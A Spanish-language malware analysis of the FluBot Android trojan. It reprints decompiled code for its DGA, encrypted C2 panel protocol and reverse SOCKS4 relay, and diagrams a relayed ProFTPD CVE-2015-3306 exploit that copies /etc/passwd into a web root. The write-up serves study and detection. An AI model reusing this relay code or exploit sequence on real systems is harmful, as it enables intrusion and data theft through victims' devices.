El malware conocido como FluBot actua como Spyware, Spammer de SMS, y Troyano bancario. Dicho malware tuvo como objetivo inicial España, donde de hecho se produjeron múltiples arrestos gracias a las autoridades. Posteriormente se extendió mundialmente "como la gripe", de ahí su nombre. Un ejemplo de plantilla de robo de credenciales se puede ver a continuación:

![Captura del análisis de FluBot](<images/flubot.webp>)


Todas las funcionalidades se encuentran mejor desarrolladas en el [análisis de FluBot publicado por Proofpoint](https://www.proofpoint.com/us/blog/threat-insight/flubot-android-malware-spreading-rapidly-through-europe-may-hit-us-soon). En nuestro caso, vamos a proceder con un estudio más orientado a la técnicas a investigar. El malware es modular por definición, conteniendo la mayor parte de su código malicioso escondido en un fichero JSON guardado en los recursos del APK. Aunque la extensión sugiere un documento JSON, el cargador copia el recurso al almacenamiento privado de la aplicación, lo descifra y lo utiliza como un DEX. Esta preparación es local: el fichero ya forma parte de la APK y no se descarga durante la ejecución.

La muestra genera dominios mediante un DGA, selecciona un panel accesible por HTTP y recibe órdenes dentro de respuestas cuyo cuerpo está protegido mediante RSA y un cifrado XOR propio. Una de esas órdenes activa un relé SOCKS4 inverso. El teléfono abre tanto el canal de control como los subcanales hacia el C2, interpreta en ellos solicitudes `CONNECT` y crea una tercera conexión hacia el destino indicado por el operador. Esto, a todos los efectos equivale a las técnicas:  [T1604, Proxy Through Victim](https://attack.mitre.org/techniques/T1604/) y [T1428, Exploitation of Remote Services](https://attack.mitre.org/techniques/T1428/). Aunque también se apoya en [T1509, Non-Standard Port](https://attack.mitre.org/techniques/T1509/), ocasionado a que el código ofrece plena libertad en la selección de puerto SOCKS usado, y e ningún momento se limita el uso a el puerto reservado por IANA.

El proceso de ingeniería inversa se apoya en la APK contenedora y en el DEX reconstruido a partir del recurso JSON cifrado:

| Artefacto estudiado | Función                                                                  | SHA-256                                                            |
| ------------------- | ------------------------------------------------------------------------ | ------------------------------------------------------------------ |
| APK contenedora     | Muestra con el cargador y `assets/fBbBL.json`                            | `30937927e8891f8c0fd2c7b6be5fbc5a05011c34a7375e91aad384b82b9e6a67` |
| `fBbBL.dex`         | Etapa reconstruida que implementa el DGA, el panel HTTP y el relé SOCKS4 | `27ed9910cd1e4f2357df3d687bb8a375b97c1a8655cf0c30a64eff495a9b3b1c` |

### Análisis estático de `DexLoader`

#### Direccionamiento del PCAP publicado

Los PCAP finales del estudio se remapearon después de la captura para evitar que las IP privadas de servicios emulados activen reglas de política. Los comandos, datos del APK y ejemplos históricos que aparecen más abajo describen el laboratorio **original**; no se cambian retroactivamente. Para analizar o citar el PCAP final se usan estas direcciones:

| IP del laboratorio original | IP en el PCAP final |
| --- | --- |
| `10.106.7.20` | `11.106.7.20` |

La transformación conserva paquetes y contenido salvo las direcciones equivalentes de cabecera y, cuando aplica, DNS o literales de aplicación. El mapa y los hashes están en `02-analysis/metadata/inventario/REMAPEO_IPS_PUBLICAS_20261227.md`. Estas IP públicas son sustitutos sintéticos para capturas aisladas, no atribuciones de los servicios reales.

El PCAP final de proxy usa TCP/4444 para el subcanal SOCKS4, como el escenario descrito abajo. La versión intermedia con TCP/1080 se conserva en `old/`; el cambio y sus hashes figuran en `02-analysis/metadata/inventario/RESTAURACION_PUERTOS_PROXY_20261227.md`. T1509 acompaña a T1604 en esa conexión, como técnica colateral del PCAP.


La carga del JSON comienza en la clase `sort.furnace.option.NOyFcUaIeCgFiIcLzDl`, declarada como `Application` en el manifiesto. El método `attachBaseContext(Context)` obtiene primero el directorio privado donde preparará la segunda etapa:

```java
String strPeasanttimber = peasanttimber(
    coverhappy(this.GDxBcPhWtGiWyBzTbDiNbImTpEkUkMlYdFeIaKcJhJjGgFrLqShHh)
);
```

El método `coverhappy()` contiene numerosas operaciones de relleno, pero su resultado depende únicamente de la llamada a `Context.getDir()`:

```java
public File coverhappy(Context context) {
    // Operaciones de relleno sin efecto sobre el valor devuelto.
    return context.getDir(this.UDuDwRoYtTiLpNhDtTlZuWjPsLhCr, 0);
}
```

El nombre almacenado en el atributo se construye mediante `birthrobot()` y `signtail()`. La segunda rutina aplica XOR con `0x26` a trece bytes y obtiene la cadena `DynamicOptDex`. Android transforma ese nombre en el directorio privado `app_DynamicOptDex`.

El método `peasanttimber()` se limita a recuperar su ruta absoluta:

```java
public String peasanttimber(File file) {
    return file.getAbsolutePath();
}
```

La siguiente cadena de envoltorios añade el nombre `fBbBL.json` a esa ruta:

```java
String strFiretrial = firetrial(strPeasanttimber);

public String firetrial(String str) {
    return attendmerry(str);
}

public String attendmerry(String str) {
    return elementaddict(str).getAbsolutePath();
}

public File elementaddict(String str) {
    return new File(
        str,
        this.ZUmOsEwHdJcYoRlHwDrTjJgOzUqMeMdAnUyTcXhCrGdKaKzCkTuGgSq
    );
}
```

El fichero de destino no debe confundirse con el recurso original. La APK contiene `assets/fBbBL.json`; el cargador crea otro fichero con el mismo nombre dentro de `app_DynamicOptDex`, copia allí el recurso y sustituye su contenido por el resultado del descifrado:

```java
boolean zTwiceworth = twiceworth(strFiretrial);

public boolean twiceworth(String str) {
    return new QAtSqIoGfQyGkIiGnTjJwBbZmGzYxUrFnUsHfDwEcKtXxXr()
        .upsetbeef(
            str,
            this.GDxBcPhWtGiWyBzTbDiNbImTpEkUkMlYdFeIaKcJhJjGgFrLqShHh,
            this.ZUmOsEwHdJcYoRlHwDrTjJgOzUqMeMdAnUyTcXhCrGdKaKzCkTuGgSq
        );
}
```

La cadena relevante atraviesa los métodos `upsetbeef()`, `indicateblame()`, `ignorenotable()`, `noteinfant()`, `westhumor()` y `quarterdisplay()`. El método `indicateblame()` abre el recurso, lo copia al directorio privado, lee sus bytes, aplica la transformación implementada por las rutinas restantes y escribe el resultado sobre el fichero de destino. Las funciones `westhumor()` y `quarterdisplay()` contienen la operación RC4 utilizada en esta fase.

Después de ejecutar la muestra, el directorio privado contiene el recurso procesado y el DEX preparado por Android:

```powershell
PS: adb shell
```

```text
generic_x86:/ # cd /data/data/com.tencent.mm/app_DynamicOptDex
generic_x86:/data/data/com.tencent.mm/app_DynamicOptDex # ls
fBbBL.dex fBbBL.json
```

El artefacto procesado puede recuperarse de manera sencilla:

```powershell
PS: adb pull /data/data/com.tencent.mm/app_DynamicOptDex/fBbBL.json .
```

### Análisis del fichero `fBbBL.json`

La cabecera del contenido descifrado demuestra que no se trata de JSON, sino de un DEX versión 037:

```text
64 65 78 0a 30 33 37 00
d  e  x  \n 0  3  7  \0
```

El código de interés se encuentra en `com.example.myapplicationtest`. La clase `Bot` inicia el comportamiento principal mediante `Main(Context)`. El método conserva el contexto, instala un manejador global de excepciones, deshabilita el componente `MainActivity`, carga los textos, obtiene el identificador de víctima y crea un hilo para el flujo de red:

```java
public static void Main(Context context2) {
    if (context != null) {
        return;
    }

    context = context2;
    Thread.setDefaultUncaughtExceptionHandler(new MyExceptionHandler());
    context.getPackageManager().setComponentEnabledSetting(
        new ComponentName(context, (Class<?>) MainActivity.class),
        2,
        1
    );
    LangTxt.Main(context);
    BotId.GetBotId(context);
    new Thread(new AnonymousClass1()).start();
}
```

La clase `BotId` recupera el identificador de `SharedPreferences`. Si todavía no existe, genera un UUID, lo convierte a mayúsculas, elimina los guiones y lo persiste. El resultado ocupa 32 caracteres ASCII:

```java
if (string == null) {
    botId = UUID.randomUUID()
        .toString()
        .toUpperCase()
        .replaceAll("-", "");

    SharedPreferences.Editor editorEdit = sharedPreferences.edit();
    editorEdit.putString(preferenceKey, botId);
    editorEdit.commit();
}
```

El identificador se reutiliza tanto en el cuerpo de las peticiones HTTP como en el saludo binario del relé SOCKS.

El hilo creado por `Bot.Main()` no continúa hasta que el DGA encuentra un dominio válido. Si no lo consigue, espera 70 segundos antes de volver a consultar el valor:

```java
while (DGA.GetHost() == null) {
    Utils.Sleep(70);
}

Bot.GetInjectsServer();
Spammer.Main(Bot.context);
Bot.WakeHack();
Bot.ProcessCommands();
```

El método `GetInjectsServer()` crea otro hilo. Por ello, la recuperación de inyecciones y el bucle `ProcessCommands()` pueden generar peticiones concurrentes una vez seleccionado el panel; el código no establece que `GET_INJECTS_LIST` deba preceder siempre a `PING`.

El primer paso del flujo de red consiste en seleccionar el panel. Para ello, la clase `DGA` calcula una semilla a partir del año y del mes local de Android. La constante final `1136` forma parte del algoritmo:

```java
private static void GetSeed() {
    int year = Calendar.getInstance().get(Calendar.YEAR);
    int month = Calendar.getInstance().get(Calendar.MONTH);

    long value = year ^ month;
    value *= 2;
    value *= year ^ value;
    value *= month ^ value;
    value *= value;
    seed = value + 1136;
}
```

El mes usa la numeración de `Calendar.MONTH`, cuyo intervalo comienza en cero. Como la semilla cambia con esos dos valores, la secuencia de candidatos también cambia mensualmente.

El método `FindHost()` genera hasta 2.000 nombres y distribuye su comprobación en un grupo de 50 hilos. Cada etiqueta contiene quince caracteres elegidos entre `a` e `y`:

```java
GetSeed();
ThreadPoolExecutor executor =
    (ThreadPoolExecutor) Executors.newFixedThreadPool(50);

Random random = new Random(seed);

for (int i = 0; i < MAX_HOSTS; i++) {
    String name = "";
    for (int j = 0; j < 15; j++) {
        name = name + ((char) (random.nextInt(25) + 97));
    }

    if (i % 3 == 0) {
        candidate = name + ".ru";
    } else if (i % 2 == 0) {
        candidate = name + ".com";
    } else {
        candidate = name + ".cn";
    }

    executor.submit(
        new $$Lambda$DGA$s_X69aJ2fAhaPbmAo_ec0lS5TOo(
            selected,
            candidate,
            found
        )
    );
}
```

El método de validación aplica dos pruebas. `Utils.IsReachable()` llama realmente a `InetAddress.getByName()`, por lo que solo comprueba que el nombre pueda resolverse. Si existe una respuesta DNS, `PanelReq.Send()` envía el mensaje `PREPING,` al dominio candidato. El primer candidato que obtiene tanto la respuesta DNS como una respuesta válida a `PREPING` se conserva como C2:

```java
static void validate(
        AtomicReference selected,
        String candidate,
        AtomicBoolean found) {

    if (Thread.currentThread().isInterrupted()
            || selected.get() != null
            || !Utils.IsReachable(candidate)
            || PanelReq.Send(candidate, "PREPING,") == null) {
        return;
    }

    selected.set(candidate);
    found.set(true);
}
```

Esto produce consultas DNS concurrentes y, únicamente para los nombres que resuelvan, peticiones HTTP de validación. Además, conviene concretar que con respuesta válida no se busca expresar un simple 200 OK, válida implica que el malware pueda decodificar, autenticar y descifrar según el formato usado por el troyano.

Todas las comunicaciones con el panel pasan por la clase `PanelReq`. Esta fija TCP/80 y la ruta `/poll.php`. Esta ruta es precisamente la usada en Emerging Threats para la detección, y la firma de la regla viene compartida por Proofpoint en su análisis, siendo 2031445. El transporte no utiliza TLS pero si se usa cifrado y codificación; la aplicación protege el cuerpo mediante una clave efímera de diez letras, RSA y una transformación XOR propia:

```java
HttpCom httpCom = new HttpCom();
httpCom.SetPort(80);
httpCom.SetHost(host);
httpCom.SetPath("/poll.php");

String sessionKey = "";
SecureRandom random = new SecureRandom();
for (int i = 0; i < 10; i++) {
    sessionKey = sessionKey + ((char) (random.nextInt(25) + 97));
}

String identity = BotId.GetBotId(null) + "," + sessionKey;
String encryptedIdentity = EncryptRSA(identity);

byte[] payload = input.getBytes(StandardCharsets.UTF_8);
Encrypt(payload, sessionKey.getBytes(StandardCharsets.US_ASCII), true);

httpCom.SetPostContent(String.format(
    "%s\r\n%s",
    encryptedIdentity,
    Base64.encodeToString(payload, Base64.NO_WRAP)
));
httpCom.SetPost(true);
```

La primera línea contiene en Base64 el `BotId` y la clave de sesión cifrados con la clave pública RSA integrada. La segunda contiene el mensaje de aplicación transformado mediante XOR y codificado en Base64. La forma observable de la petición es:

```http
POST /poll.php HTTP/1.1
Host: <dominio_seleccionado>
Content-Length: <longitud>

<base64_rsa(BotId,clave_sesion)>
<base64_xor(mensaje,clave_sesion)>
```

El cuerpo de respuesta contiene un único valor Base64. Tras decodificarlo y revertir el XOR, la aplicación exige que la primera línea coincida con el mismo `BotId` y la misma clave efímera. Solo entonces devuelve el texto situado después de `\r\n`:

```java
byte[] decoded = Base64.decode(httpCom.GetOutputString(), Base64.DEFAULT);
Encrypt(decoded, sessionKeyBytes, false);

String[] parts = new String(decoded, StandardCharsets.UTF_8)
    .split("\r\n", 2);

if (parts.length == 2 && parts[0].equals(identity)) {
    return parts[1];
}
return null;
```

Por tanto, una respuesta válida tiene esta representación lógica antes de aplicar XOR y Base64:

```text
<BotId>,<clave_sesion>
<orden_o_respuesta>
```

La clave cambia en cada petición. Sin la clave privada del panel original no es posible recuperar desde el primer campo la clave efímera que permitiría generar respuestas válidas para la muestra. Es decir, abría que parchear el apk e insertarle una clave contralada, en caso de que se quisiera emular tráfico con el malware ejecutándose en una máquina virtual. El laboratorio conserva el protocolo, pero utiliza un par RSA controlado y un cliente Python emulado. El siguiente esquema original resume esa separación entre RSA y XOR:

![Captura del análisis de FluBot](<images/Pasted image 20260620192438.png>)

Tras explicar de manera general el funcionamiento del canal, conviene volver a qué sucede secuencialmente en el canal. Tras obtener una respuesta válida para `PREPING` el hilo de inyecciones enumera los paquetes instalados y envía el mensaje `GET_INJECTS_LIST,` seguido de la lista separada por comas:

```java
List<ApplicationInfo> applications =
    context.getPackageManager().getInstalledApplications(128);

String packages = "";
for (int i = 0; i < applications.size(); i++) {
    packages = packages + applications.get(i).packageName;
    if (i != applications.size() - 1) {
        packages = packages + ",";
    }
}

String response = PanelReq.Send("GET_INJECTS_LIST," + packages);
```

En paralelo, `ProcessCommands()` envía periódicamente `PING` con la versión del malware, la versión de Android, el fabricante, el modelo, el idioma, el tiempo de actividad y el operador de red. Esta petición es la que consume los comandos del panel en su respuesta.

```java
String response = PanelReq.Send(String.format(
    "%s,%s,%s,%s,%s,%s,%d,%s",
    "PING",
    "3.1",
    Build.VERSION.RELEASE,
    Build.MANUFACTURER,
    Build.MODEL,
    language,
    Integer.valueOf(uptimeSeconds),
    networkOperatorName
));
```

Una respuesta funcional se divide por la primera coma. La primera parte identifica la orden y la segunda contiene sus argumentos:

```java
String[] command = response.split(",", 2);
if (command.length == 2) {
    HandleCommand(command[0], command[1]);
}
```

El despachador solo procesa las órdenes cuando `Utils.HasPermissions(context, ProgConfig.PERMISSIONS)` devuelve un resultado positivo. Entre las disponibles se encuentra `SOCKS`; el valor se divide por el primer carácter `:` y se interpreta como host y puerto:

```java
String[] endpoint = arguments.split(":", 2);
if (endpoint.length != 2) {
    return;
}

new Thread(new AnonymousClass2(endpoint)).start();
```

La orden que activa el relé adopta esta forma:

```text
SOCKS,<host_c2>:<puerto_control>
```

Al procesar la orden, el constructor de `SocksClient` abre una conexión TCP saliente al extremo indicado, activa `SO_KEEPALIVE` y conserva el host para los subcanales que se abrirán posteriormente:

```java
SocksClient(String host, int port) {
    try {
        Socket socket = new Socket(host, port);
        this.socket = socket;
        socket.setKeepAlive(true);
        this.host = host;
        Connect();
    } catch (Exception e) {
        e.printStackTrace();
    }
}
```

Al establecer el canal de control, la víctima envía tres campos en orden: la constante `181030` como entero de cuatro bytes, la longitud del `BotId` como otro entero de cuatro bytes y el propio identificador en UTF-8. Ambos enteros se serializan en *big-endian*.

```java
outputStream.write(Int2bytes(181030));
String botId = BotId.GetBotId();
outputStream.write(Int2bytes(botId.length()));
outputStream.write(String2bytes(botId));
```

Para un identificador de 32 caracteres, el saludo comienza así desde víctima a C2:

```mermaid
%%{init: {"packet": {"bitsPerRow": 32, "bitWidth": 20, "rowHeight": 50, "showBits": false}}}%%
packet
    +8: "u32be magic (181030)"
    +8: "u32be longitud BotId (32)"
    +16: "BotId ASCII (32 bytes)"
```

Después del saludo, el C2 envía números de puerto de dos bytes por el mismo canal. Cada valor positivo hace que la víctima cree un hilo y abra una nueva conexión TCP hacia el mismo host del C2, pero al puerto recibido:

```java
while (true) {
    byte[] portBytes = new byte[2];
    if (inputStream.read(portBytes) == -1) {
        return;
    }

    int dataPort = Bytes2short(portBytes) & 0xffff;
    if (dataPort > 0) {
        new Thread(new AnonymousClass1(dataPort)).start();
    }
}
```

El método `Proxy(int)` no escucha conexiones entrantes en Android. Abre otro socket saliente al C2 y espera que el operador escriba en él una solicitud SOCKS4:

```java
Socket c2DataSocket = new Socket();
c2DataSocket.connect(new InetSocketAddress(this.host, dataPort));
c2DataSocket.setTcpNoDelay(true);
c2DataSocket.setSoLinger(false, 0);

InputStream inputStream = c2DataSocket.getInputStream();
OutputStream outputStream = c2DataSocket.getOutputStream();
```

La implementación admite únicamente la versión 4 del protocolo y la operación `CONNECT`. Cualquier otro valor provoca el código de rechazo `0x5b` y el cierre del subcanal:

```java
if (inputStream.read() != 4) {
    outputStream.write(91);
    c2DataSocket.close();
    return;
}

if (inputStream.read() != 1) {
    outputStream.write(91);
    c2DataSocket.close();
    return;
}
```

Después lee el puerto de destino, la dirección IPv4 y un `USERID` terminado en cero. La petición (en el sentido C2-víctima) tiene la estructura definida por SOCKS4:

```mermaid
%%{init: {"packet": {"bitsPerRow": 32, "bitWidth": 30, "rowHeight": 50, "showBits": false}}}%%
packet
    +4: "VN (0x04)"
    +4: "CD (0x01 CONNECT)"
    +6: "Puerto destino u16be"
    +8: "IPv4 destino (4 bytes)"
    +8: "USERID ASCII (longitud variable)"
    +2: "0x00"
```

Tras esto, la víctima abre una tercera conexión TCP hacia el destino solicitado:

```java
Socket targetSocket = new Socket();
targetSocket.connect(new InetSocketAddress(destinationIp, destinationPort));

InputStream targetInput = targetSocket.getInputStream();
OutputStream targetOutput = targetSocket.getOutputStream();
```

Si la conexión tiene éxito, la víctima devuelve la respuesta SOCKS4 positiva. Los seis bytes finales se rellenan con cero en vez de repetir el puerto y la dirección enlazados:

```java
outputStream.write(0);
outputStream.write(90);
outputStream.write(new byte[6]);
outputStream.flush();
```

Finalmente, dos hilos copian bloques de hasta 512 bytes en ambos sentidos entre el subcanal del C2 y el socket del destino. A partir de ese momento, cualquier servicio puede intentar ser explotado gracias al relé. 

El siguiente esquema conserva la representación original de los tres flujos TCP implicados:

![Captura del análisis de FluBot](<images/Pasted image 20260620180901.png>)

Como ejemplo de explotación para el caso práctico tenemos [CVE-2015-3306](https://nvd.nist.gov/vuln/detail/CVE-2015-3306). La vulnerabilidad (FTP) afecta al módulo `mod_copy` de ProFTPD 1.3.5 y permite operar sobre rutas arbitrarias mediante `SITE CPFR` y `SITE CPTO`. La primera orden selecciona el origen y la segunda solicita su copia a otro destino. Un ejemplo sería el uso de `/etc/passwd` como ruta de origen y una ruta bajo `/var/www/html/` como destino. La [RFC 959](https://www.rfc-editor.org/rfc/rfc959) define `SITE` como el mecanismo para servicios específicos del sistema; `CPFR` y `CPTO` son extensiones de ProFTPD.

### Secuencia comunicativa

El diagrama muestra lo que se visualiza a nivel de red para esta muestra. Tras la resolución y validación del dominio, la recuperación de inyecciones y el sondeo `PING` pueden ejecutarse en paralelo. La orden `SOCKS` habilita después un canal de control, un subcanal hacia el C2 y la conexión final que convierte a la víctima en relé.

```mermaid
sequenceDiagram
    participant V as Víctima Android
    participant DNS as Resolutor DNS
    participant H as Panel HTTP
    participant C as C2 SOCKS
    participant F as Servidor FTP controlado

    Note over V: Descifrado y carga local de fBbBL.json sin tráfico de red
    Note over V: Generación o recuperación del BotId

    loop Hasta encontrar un dominio válido entre los candidatos del DGA
        V->>DNS: Consulta A del dominio candidato
        DNS-->>V: Respuesta positiva o error
        opt El dominio resuelve
            V->>H: TCP/80 y POST /poll.php con PREPING cifrado
            H-->>V: Respuesta HTTP autenticada con la clave efímera
        end
    end

    par Recuperación de inyecciones
        V->>H: POST /poll.php con GET_INJECTS_LIST y paquetes instalados
        H-->>V: Lista cifrada de inyecciones
    and Bucle de órdenes
        V->>H: POST /poll.php con PING y datos del dispositivo
        H-->>V: Respuesta cifrada SOCKS con host y puerto de control
    end

    Note over V: HandleCommand exige los permisos configurados
    V->>C: TCP al puerto de control
    V->>C: magic 181030, longitud y BotId
    C-->>V: Puerto del subcanal en 2 bytes big-endian
    V->>C: Nueva TCP al puerto de datos indicado
    C-->>V: SOCKS4 CONNECT con destino IPv4 y puerto FTP
    V->>F: Nueva TCP hacia el destino solicitado
    F-->>V: Banner FTP
    V-->>C: Respuesta SOCKS4 00 5A y banner retransmitido

    C->>V: USER y PASS
    V->>F: USER y PASS
    F-->>V: Respuestas FTP
    V-->>C: Respuestas FTP retransmitidas

    C->>V: SITE CPFR /etc/passwd
    V->>F: SITE CPFR /etc/passwd
    F-->>V: 350 Ready for destination name
    V-->>C: 350 retransmitido

    C->>V: SITE CPTO /var/www/html/pwned.txt
    V->>F: SITE CPTO /var/www/html/pwned.txt
    F-->>V: 250 Copy successful
    V-->>C: 250 retransmitido
```

### Laboratorio de generación del PCAP

El laboratorio emula íntegramente el comportamiento de red mediante Python; no ejecuta la APK. No solo se requiere modificar el APK para no tener problemas de llaves criptográficas (ya se ha comentado en el desarrollo) sino que además, el algoritmo DGA es extremadamente complejo de emular. Habría que poner en producción múltiples servicios, debido al carácter cambiante del algoritmo. En ningún caso tendríamos un escenario controlado. Con el objetivo de tener control, se reproduce el DGA ya reducido a un dominio controlado.

| Entidad | Dirección y servicio | Procedencia |
|---|---|---|
| Víctima emulada | `10.106.7.10` | Dirección privada asignada al cliente dentro de la topología aislada. |
| Resolutor DNS | `8.8.8.8:53` | Dirección publicada para Google Public DNS; el servicio se emula dentro del *namespace* aislado. |
| C2 de FluBot | `189.165.94.67:80`, `:9000` y `:4444` | Spamhaus documentó `189.165.94.67` como una de las respuestas A del dominio FluBot `gurbngbcxheshsj.ru` dentro de su infraestructura *fast-flux*. TCP/80 conserva el panel observado; TCP/9000 y TCP/4444 son puertos controlados del relé emulado. |
| Objetivo FTP | `10.106.7.20:21` | Host privado controlado dentro de la red de la víctima. Lo selecciona el operador del escenario y no se atribuye a FluBot. |


